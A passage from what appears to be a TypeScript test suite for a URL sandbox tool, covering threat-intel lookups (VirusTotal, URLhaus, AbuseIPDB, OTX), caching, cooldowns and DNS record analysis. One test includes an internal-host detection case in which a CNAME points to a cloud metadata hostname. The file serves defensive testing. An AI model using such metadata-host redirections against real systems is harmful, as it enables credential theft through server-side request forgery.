    // AbuseIPDB missing credentials -> NOT_CONFIGURED, NOT cached
    const unconf = await abuse.lookupIndicator('93.184.216.34', 'ipv4');
    assert.equal(unconf.available, false);
    assert.equal(unconf.errorCode, 'NOT_CONFIGURED');
    assert.equal(abuse.getCacheSize(), 0);

    // Unsupported type -> UNSUPPORTED_TYPE, NOT cached
    const unsup = await uh.lookupIndicator('CVE-2026-9999', 'cve');
    assert.equal(unsup.available, false);
    assert.equal(unsup.errorCode, 'UNSUPPORTED_TYPE');
    assert.equal(uh.getCacheSize(), 0);
  });

  // 43. VirusTotal HTTP 404 returns available unknown (not indexed), is cached, and never proves benign
  await runTest('43. Stage 5C-3: VirusTotal HTTP 404 returns unknown/not-indexed (not error), caches negative result, never yields benign', async () => {
    let clockMs = Date.parse('2026-06-15T12:00:00.000Z');
    let vtCalls = 0;

    const registry = new ExternalThreatIntelRegistry({
      cacheTtlMs: 5 * 60 * 1000,
      nowFn: () => clockMs,
      apiKeyOverrides: {
        virustotal: 'test-vt-key',
        urlhaus: 'test-uh-key',
        alienvault_otx: 'test-otx-key',
      },
      fetchFn: async (input) => {
        const url = String(input);
        if (url.includes('virustotal.com')) {
          vtCalls += 1;
          return jsonResponse({ error: { code: 'NotFoundError', message: 'URL not found' } }, 404);
        }
        if (url.includes('urlhaus-api.abuse.ch')) {
          return jsonResponse({ query_status: 'no_results' });
        }
        return jsonResponse({ pulse_info: { count: 0 } });
      },
    });

    const vt = registry.getProvider('virustotal')!;
    const first404 = await vt.lookupIndicator('https://never-seen-before.example.org/x', 'url');
    assert.equal(first404.available, true, 'VT 404 must be available=true (not UPSTREAM_ERROR)');
    assert.equal(first404.errorCode, undefined);
    assert.equal(first404.reputation, 'unknown');
    assert.equal(first404.reputationScore, null);
    assert.equal(first404.metadata?.notIndexed, true);
    assert.equal(first404.metadata?.httpStatus, 404);
    assert.ok(first404.summary.toLowerCase().includes('not indexed'));
    assert.equal(vtCalls, 1);

    // Negative/not-indexed result is cached and served immediately on repeat lookup
    const cached404 = await vt.lookupIndicator('https://never-seen-before.example.org/x', 'url');
    assert.equal(cached404.available, true);
    assert.equal(cached404.reputation, 'unknown');
    assert.equal(cached404.metadata?.cacheHit, true);
    assert.equal(cached404.metadata?.notIndexed, true);
    assert.equal(vtCalls, 1);

    // Run Threat Intel Correlation module when all providers only return not-indexed/unknown:
    // status MUST be 'partial' (not 'completed'), so risk assessment NEVER declares 'benign'
    const target = validateAndNormalizeSandboxUrl('https://never-seen-before.example.org/x').target!;
    const tiOut = await runThreatIntelCorrelationModule({
      target,
      resolvedIps: ['93.184.216.34'],
      internalIndicators: [],
      internalEvents: [],
      internalDetections: [],
      internalIncidents: [],
      providerRegistry: registry,
      allowExternalProviders: true,
    });

    assert.equal(tiOut.module.status, 'partial');
    assert.equal(
      tiOut.providerResults.some((p) => p.status === 'error'),
      false,
      'VT 404 must not be marked as provider status error',
    );
    const makeCleanMod = (moduleId: SandboxAnalysisModule['moduleId']): SandboxAnalysisModule => ({
      moduleId,
      name: moduleId,
      status: 'completed',
      provenance: 'LOCAL_TELEMETRY',
      startedAt: new Date(clockMs).toISOString(),
      completedAt: new Date(clockMs).toISOString(),
      summary: 'Completed clean',
      limitations: [],
      findings: [],
    });

    const assessment = calculateSandboxRiskAssessment({
      modules: [
        makeCleanMod('url_scanner'),
        makeCleanMod('domain_intelligence'),
        makeCleanMod('ssl_tls_analysis'),
        makeCleanMod('ip_reputation'),
        makeCleanMod('website_inspection'),
        tiOut.module,
      ],
      findings: tiOut.module.findings,
      providerResults: tiOut.providerResults,
    });
    assert.equal(assessment.score, 0);
    assert.notEqual(
      assessment.verdict,
      'benign',
      'Unindexed/unknown threat intelligence must NEVER produce a benign verdict',
    );
    assert.equal(assessment.verdict, 'inconclusive');
  });

  // 44. Cooldown behavior: distinct uncached requests honor cooldown while cached requests succeed immediately
  await runTest('44. Stage 5C-3: Provider cooldowns apply to distinct uncached queries while cached queries bypass cooldown', async () => {
    let clockMs = Date.parse('2026-06-15T12:00:00.000Z');
    let vtFetches = 0;

    const registry = new ExternalThreatIntelRegistry({
      cacheTtlMs: 5 * 60 * 1000,
      nowFn: () => clockMs,
      apiKeyOverrides: { virustotal: 'test-vt-key' },
      fetchFn: async () => {
        vtFetches += 1;
        return jsonResponse({
          data: { attributes: { last_analysis_stats: { malicious: 0, harmless: 45 } } },
        });
      },
    });

    const vt = registry.getProvider('virustotal')!;

    // First uncached query acquires VT 15s cooldown
    const first = await vt.lookupIndicator('https://alpha.example.org/', 'url');
    assert.equal(first.available, true);
    assert.equal(vtFetches, 1);

    // 2s later: SAME query hits cache immediately (no cooldown violation)
    clockMs += 2000;
    const sameCached = await vt.lookupIndicator('https://alpha.example.org/', 'url');
    assert.equal(sameCached.available, true);
    assert.equal(sameCached.metadata?.cacheHit, true);
    assert.equal(vtFetches, 1);

    // Still within 15s cooldown: DIFFERENT uncached query MUST be rate-limited
    const distinctBlocked = await vt.lookupIndicator('https://beta.example.org/', 'url');
    assert.equal(distinctBlocked.available, false);
    assert.equal(distinctBlocked.errorCode, 'RATE_LIMITED');
    assert.equal(vtFetches, 1);

    // Advance past 15s cooldown -> distinct query succeeds
    clockMs += 14000;
    const distinctAllowed = await vt.lookupIndicator('https://beta.example.org/', 'url');
    assert.equal(distinctAllowed.available, true);
    assert.equal(distinctAllowed.metadata?.cacheHit, false);
    assert.equal(vtFetches, 2);
  });

  // 45. Intra-investigation deduplication, URL/domain priority before IP, and primary public IP prioritization
  await runTest('45. Stage 5C-3: Orchestrator prioritizes target URL/domain before IP and queries only primary public IP externally', async () => {
    let clockMs = Date.parse('2026-06-15T12:00:00.000Z');
    const callOrder: string[] = [];

    const registry = new ExternalThreatIntelRegistry({
      cacheTtlMs: 5 * 60 * 1000,
      nowFn: () => clockMs,
      apiKeyOverrides: {
        virustotal: 'test-vt-key',
        abuseipdb: 'test-abuse-key',
        urlhaus: 'test-uh-key',
        alienvault_otx: 'test-otx-key',
      },
      fetchFn: async (input) => {
        const url = String(input);
        callOrder.push(url);
        if (url.includes('virustotal.com/api/v3/urls/')) {
          return jsonResponse({
            data: { attributes: { last_analysis_stats: { malicious: 3, harmless: 40 } } },
          });
        }
        if (url.includes('urlhaus-api.abuse.ch')) {
          return jsonResponse({
            query_status: 'ok',
            threat: 'malware_download',
            url_status: 'online',
          });
        }
        if (url.includes('otx.alienvault.com')) {
          return jsonResponse({ pulse_info: { count: 2 } });
        }
        if (url.includes('abuseipdb.com')) {
          return jsonResponse({
            data: { abuseConfidenceScore: 80, totalReports: 12, isp: 'Test ISP' },
          });
        }
        return jsonResponse({}, 404);
      },
    });

    const target = validateAndNormalizeSandboxUrl('https://priority-check.example.org/payload').target!;
    const now = new Date(clockMs).toISOString();

    const dnsLookup: DnsLookupFn = async () => [
      { address: '93.184.216.34', family: 4 },
      { address: '93.184.216.35', family: 4 },
      { address: '93.184.216.36', family: 4 },
    ];
    const transport: SafeHttpTransportFn = async () => ({
      statusCode: 200,
      headers: { 'content-type': 'text/html' },
      bodyText: '<html><head><title>Check</title></head><body>Hi</body></html>',
      bytesRead: 58,
      contentType: 'text/html',
      binarySkipped: false,
    });
    const tlsProbe: TlsProbeFn = async () =>
      makeMockTlsSummary({
        subjectCN: 'priority-check.example.org',
        subjectAltNames: ['DNS:priority-check.example.org'],
      });

    const inv = await executeSandboxInvestigation({
      investigation: {
        id: 'SBX-INV-5C3-PRIORITY',
        target,
        status: 'queued',
        verdict: 'pending',
        createdAt: now,
        updatedAt: now,
        completedAt: null,
        createdByAnalystId: 'ANL-1',
        createdByAnalystName: 'Test Analyst',
        origin: 'LOCAL_TELEMETRY',
        isSimulated: false,
        inspectionMode: 'controlled_live',
        modules: [],
        findings: [],
        evidence: [],
        providerResults: [],
        riskAssessment: null,
        aiAnalysis: null,
        report: null,
        linkedIncidentId: null,
        linkedEventIds: [],
        linkedIndicatorIds: [],
        notes: [],
      },
      internalIndicators: [],
      internalEvents: [],
      internalDetections: [],
      internalIncidents: [],
      providerRegistry: registry,
      allowExternalProviders: true,
      allowAiAnalysis: false,
      policy: LIVE_TEST_POLICY,
      dnsLookup,
      transport,
      tlsProbe,
    });

    // Primary target URL/domain queries (VT url, URLhaus url, OTX domain) MUST run BEFORE AbuseIPDB IP lookup
    const vtUrlIdx = callOrder.findIndex((u) => u.includes('virustotal.com/api/v3/urls/'));
    const otxDomainIdx = callOrder.findIndex((u) => u.includes('otx.alienvault.com/api/v1/indicators/domain/'));
    const abuseIpIdx = callOrder.findIndex((u) => u.includes('abuseipdb.com'));
    assert.ok(vtUrlIdx >= 0, 'VirusTotal URL query must execute');
    assert.ok(otxDomainIdx >= 0, 'OTX domain query must execute');
    assert.ok(abuseIpIdx >= 0, 'AbuseIPDB primary IP query must execute');
    assert.ok(vtUrlIdx < abuseIpIdx, 'Target URL lookup must run before IP reputation');
    assert.ok(otxDomainIdx < abuseIpIdx, 'Target domain lookup must run before IP reputation');

    // Only primary public IP (93.184.216.34) queried externally — secondary IPs .35 & .36 NOT queried
    assert.equal(callOrder.some((u) => u.includes('93.184.216.35')), false);
    assert.equal(callOrder.some((u) => u.includes('93.184.216.36')), false);
    const abuseCalls = callOrder.filter((u) => u.includes('abuseipdb.com'));
    assert.equal(abuseCalls.length, 1);
    assert.ok(abuseCalls[0].includes('93.184.216.34'));

    const ipMod = inv.modules.find((m) => m.moduleId === 'ip_reputation')!;
    assert.equal(ipMod.metadata?.primaryExternalIp, '93.184.216.34');
    assert.deepEqual(ipMod.metadata?.skippedSecondaryPublicIps, ['93.184.216.35', '93.184.216.36']);

    // Direct intra-investigation deduplicator check: duplicate calls reuse single invocation
    let dedupCount = 0;
    const dedupRegistry = new ExternalThreatIntelRegistry({
      cacheTtlMs: 0, // disable adapter cache to test InvestigationQueryDeduplicator specifically
      minIntervalOverrides: { abuseipdb: 0 },
      apiKeyOverrides: { abuseipdb: 'test-key' },
      fetchFn: async () => {
        dedupCount += 1;
        return jsonResponse({ data: { abuseConfidenceScore: 10, totalReports: 0 } });
      },
    });
    const dedup = new InvestigationQueryDeduplicator();
    const firstDedup = await dedup.lookup(dedupRegistry, 'abuseipdb', '93.184.216.34', 'ipv4');
    const secondDedup = await dedup.lookup(dedupRegistry, 'abuseipdb', '93.184.216.34', 'ipv4');
    assert.equal(dedupCount, 1);
    assert.equal(firstDedup?.deduplicatedInInvestigation, false);
    assert.equal(secondDedup?.deduplicatedInInvestigation, true);
  });

  // 46. URL-to-domain fallback behavior (VirusTotal 404 & URLhaus no_results -> domain fallback)
  await runTest('46. Stage 5C-3: URL-to-domain fallback distinguishes exact URL vs host-level fallback and respects cooldowns', async () => {
    let clockMs = Date.parse('2026-06-15T12:00:00.000Z');
    const targetUrl = 'https://dropper-host.example.org/new-path-999';

    // Case A: Domain fallback executes when cooldown permits (e.g. minInterval=0 or pre-cached domain)
    const fallbackRegistry = new ExternalThreatIntelRegistry({
      cacheTtlMs: 5 * 60 * 1000,
      nowFn: () => clockMs,
      minIntervalOverrides: { virustotal: 0, urlhaus: 0, alienvault_otx: 0 },
      apiKeyOverrides: {
        virustotal: 'test-vt-key',
        urlhaus: 'test-uh-key',
        alienvault_otx: null,
      },
      fetchFn: async (input) => {
        const url = String(input);
        if (url.includes('virustotal.com/api/v3/urls/')) {
          return jsonResponse({ error: { code: 'NotFoundError' } }, 404);
        }
        if (url.includes('virustotal.com/api/v3/domains/dropper-host.example.org')) {
          return jsonResponse({
            data: { attributes: { last_analysis_stats: { malicious: 7, suspicious: 1, harmless: 45 } } },
          });
        }
        if (url.includes('urlhaus-api.abuse.ch/v1/url/')) {
          return jsonResponse({ query_status: 'no_results' });
        }
        if (url.includes('urlhaus-api.abuse.ch/v1/host/')) {
          return jsonResponse({ query_status: 'ok', url_count: 14, threat: 'malware_download' });
        }
        return jsonResponse({}, 404);
      },
    });

    const target = validateAndNormalizeSandboxUrl(targetUrl).target!;
    const out = await runThreatIntelCorrelationModule({
      target,
      resolvedIps: ['93.184.216.34'],
      internalIndicators: [],
      internalEvents: [],
      internalDetections: [],
      internalIncidents: [],
      providerRegistry: fallbackRegistry,
      allowExternalProviders: true,
    });

    const vtExact = out.providerResults.find(
      (p) => p.providerId === 'virustotal' && p.metadata?.lookupScope === 'exact_url',
    );
    const vtFallback = out.providerResults.find(
      (p) => p.providerId === 'virustotal' && p.metadata?.lookupScope === 'domain_fallback',
    );
    const uhExact = out.providerResults.find(
      (p) => p.providerId === 'urlhaus' && p.metadata?.lookupScope === 'exact_url',
    );
    const uhFallback = out.providerResults.find(
      (p) => p.providerId === 'urlhaus' && p.metadata?.lookupScope === 'domain_fallback',
    );

    assert.ok(vtExact && vtFallback, 'Expected both exact_url and domain_fallback results for VirusTotal');
    assert.ok(uhExact && uhFallback, 'Expected both exact_url and domain_fallback results for URLhaus');
    assert.equal(vtExact.reputation, 'unknown');
    assert.equal(vtExact.queriedValue, targetUrl);
    assert.equal(vtFallback.reputation, 'malicious');
    assert.equal(vtFallback.queriedValue, 'dropper-host.example.org');
    assert.equal(vtFallback.metadata?.originalQueriedUrl, targetUrl);
    assert.ok(vtFallback.summary.includes('Domain-level fallback'));
    assert.equal(uhExact.reputation, 'unknown');
    assert.equal(uhFallback.reputation, 'malicious');
    assert.equal(uhFallback.metadata?.originalQueriedUrl, targetUrl);

    // Findings must clearly scope domain fallback to host-level only (capped at 'high', NOT 'critical')
    const vtFallbackFinding = out.module.findings.find((f) =>
      f.title.includes('VirusTotal Domain Fallback Verdict'),
    );
    assert.ok(vtFallbackFinding);
    assert.equal(vtFallbackFinding.severity, 'high');
    assert.ok(vtFallbackFinding.description.includes('does not alone prove the exact URL path is malicious'));
    assert.ok(vtFallbackFinding.description.includes(targetUrl));

    // Case B: Under default strict cooldowns (15s VT / 3s URLhaus), uncached domain fallback is cleanly
    // deferred by cooldown WITHOUT overwriting the exact-URL unknown result or causing an error status
    const strictRegistry = new ExternalThreatIntelRegistry({
      cacheTtlMs: 5 * 60 * 1000,
      nowFn: () => clockMs,
      apiKeyOverrides: { virustotal: 'test-vt-key', urlhaus: 'test-uh-key' },
      fetchFn: async (input) => {
        const url = String(input);
        if (url.includes('virustotal.com/api/v3/urls/')) {
          return jsonResponse({ error: { code: 'NotFoundError' } }, 404);
        }
        if (url.includes('urlhaus-api.abuse.ch/v1/url/')) {
          return jsonResponse({ query_status: 'no_results' });
        }
        return jsonResponse({}, 404);
      },
    });
    const strictOut = await runThreatIntelCorrelationModule({
      target,
      resolvedIps: ['93.184.216.34'],
      internalIndicators: [],
      internalEvents: [],
      internalDetections: [],
      internalIncidents: [],
      providerRegistry: strictRegistry,
      allowExternalProviders: true,
    });
    assert.equal(
      strictOut.providerResults.some((p) => p.status === 'error'),
      false,
      'Cooldown-deferred fallback must not be recorded as an error',
    );
    assert.ok(
      strictOut.module.limitations.some((l) => l.includes('domain-level fallback') && l.includes('cooldown')),
      'Expected transparent limitation explaining cooldown deferral',
    );
  });

  // 47. Deterministic risk-scoring & provenance invariants unchanged after Stage 5C-3
  await runTest('47. Stage 5C-3: Existing deterministic risk scoring invariants remain unchanged (AI=0x, clean->benign, unknown->inconclusive)', async () => {
    const now = new Date().toISOString();
    const makeMod = (
      moduleId: SandboxAnalysisModule['moduleId'],
      status: SandboxAnalysisModule['status'],
    ): SandboxAnalysisModule => ({
      moduleId,
      name: moduleId,
      status,
      provenance: 'LOCAL_TELEMETRY',
      startedAt: now,
      completedAt: now,
      summary: status,
      limitations: [],
      findings: [],
    });

    // AI_GENERATED finding must still contribute 0.0 weight
    const aiOnly = calculateSandboxRiskAssessment({
      modules: [makeMod('url_scanner', 'completed')],
      findings: [
        {
          id: 'FND-AI-ZERO',
          moduleId: 'ai_explanation',
          title: 'AI Hypothesis',
          description: 'Hypothetical risk',
          severity: 'critical',
          confidence: 99,
          evidence: [],
          source: 'Gemini',
          provenance: 'AI_GENERATED',
          timestamp: now,
          analysisStatus: 'completed',
        },
      ],
      providerResults: [],
    });
    assert.equal(aiOnly.score, 0);
    assert.equal(aiOnly.contributingFindings.length, 0);

    // IP reputation with only unknown external responses yields partial (not completed), preventing false benign
    const unknownIpRegistry = new ExternalThreatIntelRegistry({
      apiKeyOverrides: { virustotal: 'test-vt-key' },
      fetchFn: async () => jsonResponse({ error: { code: 'NotFoundError' } }, 404),
    });
    const ipOut = await runIpReputationModule({
      target: validateAndNormalizeSandboxUrl('https://93.184.216.34/').target!,
      candidateIps: ['93.184.216.34'],
      primaryIp: '93.184.216.34',
      internalIndicators: [],
      internalEvents: [],
      providerRegistry: unknownIpRegistry,
      allowExternalProviders: true,
    });
    assert.equal(ipOut.module.status, 'partial');
    assert.equal(
      ipOut.providerResults.some((p) => p.providerId === 'virustotal' && p.status === 'available' && p.reputation === 'unknown'),
      true,
    );
  });

  // =========================================================================
  // Stage 5C-4: Enhanced DNS Intelligence & Module Completion Semantics Suite
  // =========================================================================

  const makeDnsErr = (code: string, msg?: string): NodeJS.ErrnoException => {
    const err = new Error(msg ?? `DNS error ${code}`) as NodeJS.ErrnoException;
    err.code = code;
    return err;
  };

  // 48. A, AAAA, MX, NS records and successful live DNS completion without RDAP/WHOIS
  await runTest('48. Stage 5C-4: A, AAAA, MX, NS resolution completes cleanly without WHOIS/RDAP', async () => {
    const target = validateAndNormalizeSandboxUrl('https://portal.example.org/home').target!;
    const resolver: DnsRecordResolver = {
      resolve4: async () => ['93.184.216.34'],
      resolve6: async () => ['2001:4860:4860::8888'],
      resolveCname: async () => {
        throw makeDnsErr('ENODATA');
      },
      resolveMx: async () => [
        { exchange: 'mx2.example.org.', priority: 20 },
        { exchange: 'mx1.example.org.', priority: 10 },
      ],
      resolveNs: async () => ['ns1.example.org.', 'ns2.example.org.'],
      resolveTxt: async (host) =>
        host.startsWith('_dmarc.')
          ? [['v=DMARC1; p=reject; pct=100']]
          : [['v=spf1 include:_spf.example.org -all']],
      resolveCaa: async () => [{ critical: 0, issue: 'letsencrypt.org' }],
    };

    const out = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: resolver,
    });

    assert.equal(out.module.status, 'completed', 'Successful live DNS must not be marked partial just because RDAP/WHOIS is unavailable');
    assert.equal(out.module.metadata?.dnsInspectionOutcome, 'completed_live_dns');
    assert.equal(out.module.metadata?.whoisAvailable, false);
    assert.equal(out.module.metadata?.rdapAvailable, false);
    assert.equal(out.module.metadata?.registrationIntelStatus, 'unavailable_not_implemented');
    assert.deepEqual(out.resolvedIps.sort(), ['2001:4860:4860::8888', '93.184.216.34']);
    assert.deepEqual(out.module.metadata?.aRecords, ['93.184.216.34']);
    assert.deepEqual(out.module.metadata?.aaaaRecords, ['2001:4860:4860::8888']);
    assert.deepEqual(out.module.metadata?.mxRecords, ['mx1.example.org', 'mx2.example.org']);
    assert.deepEqual(out.module.metadata?.nsRecords, ['ns1.example.org', 'ns2.example.org']);
    assert.equal(out.module.metadata?.spfStatus, 'valid_hardfail');
    assert.equal(out.module.metadata?.dmarcStatus, 'enforcing_reject');
    assert.equal(out.module.metadata?.caaPresent, true);
    // All findings on a clean, well-configured domain must be informational (0 risk weight)
    assert.ok(out.module.findings.every((f) => f.severity === 'info'));
  });

  // 49. CNAME records, alias chains, cycle protection, and internal alias guard
  await runTest('49. Stage 5C-4: CNAME alias chains, cycle detection, and internal target detection', async () => {
    // Case A: Normal multi-hop CDN CNAME chain -> informational only, completed
    const target = validateAndNormalizeSandboxUrl('https://www.example.org/').target!;
    const cdnOut = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: {
        resolve4: async () => ['93.184.216.34'],
        resolve6: async () => {
          throw makeDnsErr('ENODATA');
        },
        resolveCname: async (host) => {
          if (host === 'www.example.org') return ['edge.cdn.example.net.'];
          if (host === 'edge.cdn.example.net') return ['pop42.fastcdn.example.net.'];
          throw makeDnsErr('ENODATA');
        },
      },
    });
    assert.equal(cdnOut.module.status, 'completed');
    assert.deepEqual(cdnOut.module.metadata?.cnameRecords, [
      'edge.cdn.example.net',
      'pop42.fastcdn.example.net',
    ]);
    assert.equal(cdnOut.module.metadata?.cnameCycleDetected, false);
    assert.ok(cdnOut.module.findings.every((f) => f.severity === 'info'));

    // Case B: Circular CNAME chain -> cycle detected without infinite loop
    const cycleOut = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: {
        resolve4: async () => ['93.184.216.34'],
        resolveCname: async (host) => {
          if (host === 'www.example.org') return ['loop.example.org'];
          if (host === 'loop.example.org') return ['www.example.org'];
          throw makeDnsErr('ENODATA');
        },
      },
    });
    assert.equal(cycleOut.module.metadata?.cnameCycleDetected, true);
    assert.ok(
      cycleOut.module.findings.some(
        (f) => f.title.includes('Circular DNS CNAME') && f.severity === 'medium',
      ),
    );

    // Case C: CNAME pointing to internal/metadata hostname -> high severity finding
    const internalAliasOut = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: {
        resolve4: async () => ['93.184.216.34'],
        resolveCname: async (host) =>
          host === 'www.example.org' ? ['metadata.google.internal'] : [],
      },
    });
    assert.ok(
      internalAliasOut.module.findings.some(
        (f) => f.title.includes('Internal or Reserved Hostname') && f.severity === 'high',
      ),
    );
  });

  // 50. TXT SPF extraction and policy analysis
  await runTest('50. Stage 5C-4: TXT SPF extraction and conservative policy analysis', async () => {
    assert.equal(analyzeSpfRecords(['v=spf1 ip4:93.184.216.34 -all']).policyStatus, 'valid_hardfail');
    assert.equal(analyzeSpfRecords(['v=spf1 include:_spf.example.org ~all']).policyStatus, 'valid_softfail');
    assert.equal(analyzeSpfRecords(['v=spf1 +all']).policyStatus, 'overly_permissive');
    assert.equal(analyzeSpfRecords(['v=spf1 all']).policyStatus, 'overly_permissive');
    assert.equal(analyzeSpfRecords(['v=spf1 badtoken!!! -all']).policyStatus, 'malformed');
    assert.equal(
      analyzeSpfRecords([
        'v=spf1 include:a.ex include:b.ex include:c.ex include:d.ex include:e.ex include:f.ex include:g.ex include:h.ex include:i.ex include:j.ex include:k.ex -all',
      ]).policyStatus,
      'malformed',
      'Exceeding 10 DNS-lookup mechanisms must be flagged malformed',
    );
    assert.equal(
      analyzeSpfRecords(['v=spf1 -all', 'v=spf1 ~all']).policyStatus,
      'multiple_records',
    );
    assert.equal(analyzeSpfRecords(['google-site-verification=abc']).policyStatus, 'missing');

    // Overly permissive +all in module emits medium (never critical/malicious alone)
    const target = validateAndNormalizeSandboxUrl('https://spf-weak.example.org/').target!;
    const permOut = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: {
        resolve4: async () => ['93.184.216.34'],
        resolveTxt: async (h) =>
          h.startsWith('_dmarc.') ? [] : [['v=spf1 ', 'ip4:93.184.216.34 ', '+all']],
      },
    });
    assert.equal(permOut.module.status, 'completed');
    assert.equal(permOut.module.metadata?.spfStatus, 'overly_permissive');
    const spfFinding = permOut.module.findings.find((f) =>
      f.title.includes('Overly Permissive SPF Policy'),
    );
    assert.ok(spfFinding);
    assert.equal(spfFinding.severity, 'medium');
  });

  // 51. DMARC extraction and policy analysis
  await runTest('51. Stage 5C-4: DMARC extraction and conservative policy analysis', async () => {
    assert.equal(analyzeDmarcRecords(['v=DMARC1; p=reject; rua=mailto:d@example.org']).policyStatus, 'enforcing_reject');
    assert.equal(analyzeDmarcRecords(['v=DMARC1; p=quarantine; pct=50']).policyStatus, 'enforcing_quarantine');
    assert.equal(analyzeDmarcRecords(['v=DMARC1; p=none']).policyStatus, 'monitoring_none');
    assert.equal(analyzeDmarcRecords(['v=DMARC1; p=reject; pct=0']).policyStatus, 'monitoring_none');
    assert.equal(analyzeDmarcRecords(['v=DMARC1; rua=mailto:a@example.org']).policyStatus, 'malformed');
    assert.equal(analyzeDmarcRecords(['v=DMARC1; p=invalid']).policyStatus, 'malformed');
    assert.equal(analyzeDmarcRecords(['v=DMARC1; p=reject; pct=150']).policyStatus, 'malformed');
    assert.equal(
      analyzeDmarcRecords(['v=DMARC1; p=none', 'v=DMARC1; p=reject']).policyStatus,
      'multiple_records',
    );
    assert.equal(analyzeDmarcRecords([]).policyStatus, 'missing');

    // Monitoring-only p=none emits info (0 risk); malformed DMARC emits low
    const target = validateAndNormalizeSandboxUrl('https://dmarc-check.example.org/').target!;
    const noneOut = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: {
        resolve4: async () => ['93.184.216.34'],
        resolveTxt: async (h) => (h === '_dmarc.dmarc-check.example.org' ? [['v=DMARC1; p=none']] : []),
      },
    });
    assert.equal(noneOut.module.metadata?.dmarcStatus, 'monitoring_none');
    assert.ok(noneOut.module.findings.every((f) => f.severity === 'info'));

    const malformedOut = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: {
        resolve4: async () => ['93.184.216.34'],
        resolveTxt: async (h) =>
          h === '_dmarc.dmarc-check.example.org' ? [['v=DMARC1; p=broken']] : [],
      },
    });
    assert.equal(malformedOut.module.metadata?.dmarcStatus, 'malformed');
    const dmFinding = malformedOut.module.findings.find((f) =>
      f.title.includes('Malformed DMARC Policy'),
    );
    assert.ok(dmFinding);
    assert.equal(dmFinding.severity, 'low');
  });

  // 52. CAA record extraction and missing optional records without false malicious findings
  await runTest('52. Stage 5C-4: CAA extraction and missing optional records produce zero false malicious findings', async () => {
    const caa = analyzeCaaRecords([
      { critical: 0, issue: 'digicert.com' },
      { critical: 128, issuewild: ';' },
      { critical: 0, iodef: 'mailto:sec@example.org' },
    ]);
    assert.equal(caa.present, true);
    assert.deepEqual(caa.issueAuthorities, ['digicert.com']);
    assert.equal(caa.wildcardProhibited, true);
    assert.deepEqual(caa.iodefTargets, ['mailto:sec@example.org']);
    assert.equal(caa.criticalCount, 1);

    // Domain with A record only and ENODATA for all optional records (AAAA, CNAME, MX, NS, TXT, DMARC, CAA)
    const target = validateAndNormalizeSandboxUrl('https://minimal.example.org/').target!;
    const minOut = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: {
        resolve4: async () => ['93.184.216.34'],
        resolve6: async () => {
          throw makeDnsErr('ENODATA');
        },
        resolveCname: async () => {
          throw makeDnsErr('ENODATA');
        },
        resolveMx: async () => {
          throw makeDnsErr('ENODATA');
        },
        resolveNs: async () => {
          throw makeDnsErr('ENODATA');
        },
        resolveTxt: async () => {
          throw makeDnsErr('ENODATA');
        },
        resolveCaa: async () => {
          throw makeDnsErr('ENODATA');
        },
      },
    });
    assert.equal(minOut.module.status, 'completed');
    assert.equal(minOut.module.metadata?.spfStatus, 'missing');
    assert.equal(minOut.module.metadata?.dmarcStatus, 'missing');
    assert.equal(minOut.module.metadata?.caaPresent, false);
    assert.ok(
      minOut.module.findings.every((f) => f.severity === 'info'),
      'Missing optional DNS records must never produce non-info or malicious findings',
    );
  });

  // 53. Parent/apex-domain fallback for subdomains (preserving original hostname & multi-label suffix safety)
  await runTest('53. Stage 5C-4: Parent/apex-domain fallback preserves original hostname and respects public suffixes', async () => {
    assert.deepEqual(deriveParentDomainCandidates('example.org'), []);
    assert.deepEqual(deriveParentDomainCandidates('app.sub.example.org'), [
      'sub.example.org',
      'example.org',
    ]);
    assert.deepEqual(deriveParentDomainCandidates('portal.example.co.uk'), ['example.co.uk']);
    assert.deepEqual(deriveParentDomainCandidates('example.co.uk'), []);

    const target = validateAndNormalizeSandboxUrl('https://login.portal.example.co.uk/auth').target!;
    const out = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: {
        resolve4: async (h) =>
          h === 'login.portal.example.co.uk' ? ['93.184.216.34'] : [],
        resolve6: async () => {
          throw makeDnsErr('ENODATA');
        },
        resolveCname: async () => {
          throw makeDnsErr('ENODATA');
        },
        resolveMx: async (h) => {
          if (h === 'example.co.uk') return [{ exchange: 'mail.example.co.uk', priority: 10 }];
          throw makeDnsErr('ENODATA');
        },
        resolveNs: async (h) => {
          if (h === 'example.co.uk') return ['ns1.example.co.uk'];
          throw makeDnsErr('ENODATA');
        },
        resolveTxt: async (h) => {
          if (h === 'example.co.uk') return [['v=spf1 ip4:93.184.216.34 -all']];
          if (h === '_dmarc.example.co.uk') return [['v=DMARC1; p=quarantine']];
          throw makeDnsErr('NXDOMAIN');
        },
        resolveCaa: async (h) => {
          if (h === 'example.co.uk') return [{ critical: 0, issue: 'letsencrypt.org' }];
          throw makeDnsErr('ENODATA');
        },
      },
    });

    assert.equal(out.module.status, 'completed');
    assert.equal(out.module.metadata?.hostname, 'login.portal.example.co.uk');
    assert.equal(out.module.metadata?.spfQueriedDomain, 'example.co.uk');
    assert.equal(out.module.metadata?.spfUsedParentFallback, true);
    assert.equal(out.module.metadata?.dmarcQueriedDomain, '_dmarc.example.co.uk');
    assert.equal(out.module.metadata?.dmarcUsedParentFallback, true);
    assert.equal(out.module.metadata?.caaQueriedDomain, 'example.co.uk');
    assert.equal(out.module.metadata?.caaUsedParentFallback, true);
    const parentFallbacks = out.module.metadata?.parentFallbackUsedFor as string[];
    assert.ok(parentFallbacks.includes('MX(example.co.uk)'));
    assert.ok(parentFallbacks.includes('NS(example.co.uk)'));
    assert.ok(parentFallbacks.includes('DMARC(_dmarc.example.co.uk)'));
    assert.ok(parentFallbacks.includes('CAA(example.co.uk)'));
  });

  // 54. Distinct DNS error handling: ENODATA, NXDOMAIN, timeout, resolver error, and SSRF protection
